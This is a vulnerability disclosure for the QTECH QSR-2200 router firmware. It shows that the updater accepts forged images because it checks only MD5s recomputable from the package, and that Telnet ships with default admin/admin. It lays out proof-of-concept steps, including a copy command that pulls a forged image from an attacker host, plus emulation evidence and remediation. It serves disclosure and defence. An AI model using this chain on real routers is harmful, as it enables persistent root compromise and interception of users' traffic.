# QTECH QSR-2200 — Firmware update chain performs no signature verification: attacker-built images pass the updater's MD5-only manifest check (CWE-494), reachable with factory-default `admin/admin` over Telnet (CWE-798)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 (Download of Code Without Integrity Check); secondary CWE-798 (Use of Hard-coded Credentials), CWE-328 (Use of Weak Hash) |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (PR:L = one management login, which the factory default `admin/admin` supplies; chained with CWE-798: 9.8 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`; on-path TFTP substitution: 8.1 `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| Affected firmware | `QSR-2200-10TBX-AC_1.2.2.bin.zip` (QSR-2200-10TBX-AC, firmware 1.2.2, build `20261209_093443_QSR-2200-10TBX-AC_138eaa410`) |
| SHA-256 | `769c051bc656a540029e8df4fc04029a4bc106cabecc3873fa87e46f4b0ef72d` (zip); inner `.bin` `bdb59267dfdeb835e3cdee5d2385cdf7ce1eeda2a3b3fe34cd26769505e4409f` |
| Vendor | QTECH |
| Firmware ID | B14-23 |
| Report date | 2026-12-29 |

## CVE Submission Summary
QTECH QSR-2200-10TBX-AC firmware 1.2.2 installs update archives without verifying any digital signature, relying only on attacker-recomputable MD5 hashes and a keyless CRC-32 stored inside the package itself. Running the vendor's unmodified `fs.checkBinary` verification function under QEMU confirmed that a forged package with a modified kernel and recomputed manifest hashes is accepted.
- **Affected Product & Firmware:** QTECH QSR-2200 (QSR-2200-10TBX-AC), firmware 1.2.2 (`QSR-2200-10TBX-AC_1.2.2.bin.zip`).
- **Vulnerability Type & CWE:** Missing firmware signature verification (CWE-494, primary), hard-coded default credentials `admin/admin` (CWE-798), and weak MD5 integrity hashing (CWE-328). CVSS 3.1: 8.8 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`).
- **Vulnerable Component / Function:** `/qtech/qdman` update chain: `(*fileSystem).checkBinary` (0x726990), `parseMeta` (0x726140), and `checkFileCorruptions` (0x728300) in `qdman/components/fs`.
- **Attack Vector & Preconditions:** Network-adjacent or remote IP reachability to management Telnet using factory-default `admin/admin` (privilege 15) to run `copy ... flash:image/...`, or on-path substitution of an unauthenticated TFTP firmware download; no user interaction required.
- **Confirmed Impact:** Installation of an arbitrary kernel, root filesystem, and SPI-NOR bootloader, yielding persistent root code execution, traffic interception, downgrade, or device bricking.

## Summary
The upgrade package of QTECH QSR-2200-10TBX-AC 1.2.2 is a plain tar archive (`Image`, `dtb`, `bootloader`, `METAINFO`, `OPTMETA`). Before installing it, the management daemon `/qtech/qdman` (Go, running as root) checks only (a) a keyless CRC-32 that frames the `METAINFO` JSON and (b) one **MD5 per file, read from that same `METAINFO`** — nothing in the package is signed and the device holds no trust anchor. Anyone who edits a payload therefore just recomputes the MD5s (and the CRC-32) to obtain a package the vendor updater accepts. The update command is available in the CLI (`copy <src> flash:image/...`), the CLI is exposed by Telnet that is enabled in the factory configuration, and the factory configuration contains `admin/admin` with privilege 15 — so an attacker who can reach the management address (or an on-path attacker who substitutes the unauthenticated TFTP transfer of a legitimate upgrade) can install an arbitrary kernel + root filesystem (`/boot/primary.img`) and SPI-NOR bootloader. Dynamic execution of the vendor's `fs.checkBinary` function under QEMU confirmed that the forged package is accepted while stale-hash controls are rejected.

## Vulnerability Details
**Package and manifest.** `QSR-2200-10TBX-AC_1.2.2.bin` is a POSIX tar: `./Image` (57,786,368 B, ARM64 kernel + xz-compressed initramfs), `./bootloader` (8,388,608 B, TF-A + EDK2 "PeilessSec" UEFI), `./dtb` (31,697 B), `./METAINFO` (317 B), `./OPTMETA` (97 B). `METAINFO` is not plain JSON: it is `[u32 BE JSON length 309][JSON][u32 BE CRC-32 of the JSON = 0xd257447a]`, and the JSON lists only `"model"` and per-file `"type"`/`"hash"` where each hash is a 32-hex-digit **MD5** (recomputed on the server: all three match). No signature, certificate or key material exists in the archive or on the device.

![image](image/1.png)

**Updater logic (`rootfs/qtech/qdman`, stripped Go binary, symbols recovered from `.gopclntab`, 47,257 functions).** The firmware-update package `qdman/components/fs` (170 functions) implements the whole chain: `(*fileSystem).handleCopy` → `flashCopyTargetHandler` (error string `incorrect firmware extention`; only the `.bin` suffix is checked) → `splitImage` @0x725e10 / `packImage` @0x728700 → `checkImage` @0x7265c0 / `checkBinary` @0x726990 → `saveBinary` @0x727d00 (write to `/boot` = eMMC p1, read back and run `checkBinary` again) and `flashBootloaderIfPresent` @0x71a4d0 → `runSpiflash` @0x71a050 → `exec /qtech/spiflash` (SPI NOR). `checkBinary` returns `([]byte, error)` (the extracted bootloader bytes used by `flashBootloaderIfPresent` and the verification error), unpacks the archive in memory (`github.com/gen2brain/go-unarr`), calls `parseMeta` @0x726140 (`encoding/json.Unmarshal`, `hash/crc32` IEEE table/update + `runtime.memequal` = the CRC-32 trailer check and the model whitelist `supported models: %s`) and then `checkFileCorruptions` @0x728300 for each manifest entry: `crypto/md5.Sum` → hex (`0123456789abcdef`) → `runtime.memequal` against the manifest string (`image corrupted: incorrect md5 bin hash`, `dtb corrupted: …`, `bootloader corrupted: …`; the first two were reproduced dynamically, see below). A call-graph walk (`poc/verify_calls.py`) over the transitive closure of the package (201 `qdman` functions) shows that the only cryptographic primitives it reaches are `crypto/md5` and `hash/crc32`; the 9 public-key verification routines present in the binary (`crypto/rsa.VerifyPKCS1v15/VerifyPSS`, `crypto/ecdsa.VerifyASN1`, `crypto/ed25519.VerifyWithOptions`, `crypto/x509.(*Certificate).Verify…`, used by its SSH/TLS client code) are never called by the updater.

![image](image/2.png)

**Boot side.** The 8 MiB `bootloader` contains TF-A (`Booting Trusted Firmware`) and EDK2 `PeilessSec` strings but no Secure Boot / PKCS7 / KEK / dbx / Authenticate string at all. Static inspection of the startup strings (`generateStartupFile` → `startup.nsh`, `/boot/hw.dtb`, `primary.img`, `/etc/fstab` mounting eMMC p1 as vfat `/boot`) shows that UEFI then loads `Image` and `hw.dtb` without verifying them, and no version comparison exists (`OPTMETA.version` is only displayed), so there is no anti-rollback either.

**Reachability (CWE-798).** `rootfs/etc/default-config-0-0` (and the `-gt-0-0` variant used on other board revisions, both carrying the same accounts) ships `username admin / privilege 15 / password encrypted 8c6976e5…a918`, which is the unsalted SHA-256 of `admin` (`user/user` = privilege 1), and enables Telnet on lines 19–20 (`service telnet` / `run`). `qdman` is respawned as root on the console (`/etc/inittab:17`); the Telnet/SSH service scripts live in `/etc/init.d/` (`S50telnet`, `S50sshd`, `S50dropbear`) and no forced password change on first login is implemented. Its CLI offers `copy <source:%copy_src> <target:%copy_dst>` with sources `tftp://`, `oob-tftp://`, `ftp://`, `sftp://`, `scp://` and targets `flash:image/`, `flash:data/`, boot/recovery partition. `/etc/passwd` additionally has an empty password field for `root`.

![image](image/3.png)

**Attacker model.** (1) An unauthenticated attacker with IP reachability to the management interface logs in via Telnet with `admin/admin` and runs the `copy` command against a package of their choice; (2) an on-path attacker replaces the package while it is fetched over TFTP (no authentication or encryption) during a legitimate upgrade. No user interaction is needed; nothing has to be exploited — the updater works as designed.

## Proof of Concept
Scripts are in `poc/` (all stdlib Python; `verify_calls.py` needs the conda env's capstone).

1. Unpack and confirm the manifest format: `python3 -I poc/emu/unpack.py <zip> _work/unpack` → `poc/evidence/unpack_report.txt`.
2. Forge a package — `python3 -I poc/make_forged_image.py _work/unpack/payload _work/forge` (`poc/evidence/forge_report.txt`): the kernel banner builder string of `Image` is changed (`jenkins@agent-bsr` → `attacker@lab.arpa`, 3 occurrences), the kernel is gzip-compressed again inside the vendor zimg container, the MD5 of the result (`809ca9f8c8bc0ec875e642900a7e685b`, vendor: `5cb2d164927e0372d8b0168ef486a60d`) is written into `METAINFO` and the CRC-32 trailer is recomputed; `OPTMETA.version` is set to `9.9.9`. Outputs: `evil_ok.bin` (consistent forgery), `evil_stale.bin` (same modified `Image`, **vendor** `METAINFO` kept — negative control), `evil_noboot.bin` (bootloader member and its manifest entry removed — the manifest itself is attacker-controlled).
3. Deliver it: on the device CLI (Telnet, `admin`/`admin`) run the update command with an attacker host as source, e.g. `copy tftp://192.0.2.10:6969:/evil_ok.bin flash:image/<primary>` (target syntax from the CLI help strings), or answer the TFTP request of a genuine upgrade.

The decisive check is reproduced dynamically in the Emulation Verification section: the vendor's `fs.checkBinary` returns `<nil>` (accepted) for `evil_ok.bin` and `image corrupted: incorrect md5 bin hash` for `evil_stale.bin`.

## Impact
An attacker with management reach (default `admin/admin` over Telnet) or a position on the upgrade path installs arbitrary firmware that the updater and the boot chain both accept: persistent code execution as root in the kernel + initramfs, replacement of the SPI-NOR bootloader (survives re-installation), configuration/credential theft, traffic interception and tampering for everything passing the router, and bricking. The absence of any version check also allows downgrade to any older release.

## Suggested Remediation
1. Sign every package: a canonical manifest over `Image`, `dtb`, `bootloader`, `OPTMETA` (including a monotonic version/anti-rollback counter) signed with a vendor key (e.g. Ed25519 or RSA-3072), the public key stored in the boot firmware; verify the signature in `checkBinary` before any MD5 comparison or write, and enable Secure Boot / authenticated FMP capsules in TF-A/UEFI so the boot loader refuses unsigned `Image`/`dtb`.
2. Stop using MD5/CRC-32 as integrity primitives (use SHA-256 or SHA-3 inside the signed manifest) and reject packages whose version is lower than the installed one.
3. Force a password change at first login (or unique per-device passwords), disable Telnet in the factory configuration, and fetch upgrades only over authenticated TLS (HTTPS/SFTP) with certificate pinning.

## Emulation Verification
**Environment.** The vendor initramfs (`root.cpio`, 209,504,256 B, used byte-for-byte) was booted with the Debian `6.1.0-50-arm64` kernel (sha256 `84b9c190…dfef`) plus an appended test layer (101 kernel modules and an init script); QEMU 10.2.1, TCG, 4× Cortex-A57, 2 GiB, private user and network namespaces. Each run used one VM; no `qemu-system` process was left behind.

**Level 2 — qemu-user, decisive (confirmed).** `poc/l2_checkbinary.py` copies `qdman` to a scratch file, replaces `main.main` of the copy with a 401-byte stub that keeps the original stack frame and runs `os.ReadFile(pkg)` → `fs.checkBinary(data, nil)` (the unmodified vendor function at 0x726990, package initialisation untouched), then prints the returned error. It runs inside a `bwrap` jail (`--unshare-all`, read-only vendor rootfs as `/`, `GOGC=off`) under `qemu-aarch64 -L /`:

```sh
python3 -I poc/l2_checkbinary.py _work/unpack/rootfs/qtech/qdman _work/unpack/rootfs _work/l2 \
    _work/forge/ctl_vendor_original.bin _work/forge/ctl_vendor_repacked.bin _work/forge/evil_ok.bin \
    _work/forge/evil_stale.bin _work/forge/ctl_stale_dtb.bin _work/forge/evil_noboot.bin
```

Observed (exit 0 = `checkBinary` returned a nil error; transcript in `poc/l2_evidence/transcript.txt`): the vendor package and a repacked copy are accepted; **`evil_ok.bin` (modified kernel, recomputed MD5 manifest) is accepted**; `evil_stale.bin` is rejected with the vendor's own message `image corrupted: incorrect md5 bin hash`; a one-byte change to `dtb` with the vendor manifest kept is rejected (`dtb corrupted: incorrect md5 bin hash`); `evil_noboot.bin` is accepted. The MD5 comparison is really enforced, and recomputing it is the whole bypass.

![image](image/4_emulation.png)

**Level 1 — full-system QEMU boot observation.** Running `poc/emu/build_lab.py` followed by `unshare -Urn sh -c 'ip link set lo up; exec python3 -I poc/emu/run_vm.py _work/emu _work/run3 780'` booted the vendor `/init`, completed `/qtech/start.sh` (serial number, MAC base and secrets key written by the vendor tools, with FRR and strongSwan starting), and started `/qtech/qdman` as root on the console with the forged packages visible under `/storage/poc`.

![image](image/5_emulation.png)

## References
- Firmware URL: https://ftp.qtech.ru/Router/QSR-2200/Firmware/QSR-2200-10TBX-AC_1.2.2.bin.zip
- Firmware ID: B14-23
- Reproduction: `poc/README.md`, `poc/make_forged_image.py`, `poc/l2_checkbinary.py`, `poc/verify_calls.py`, `poc/emu/`
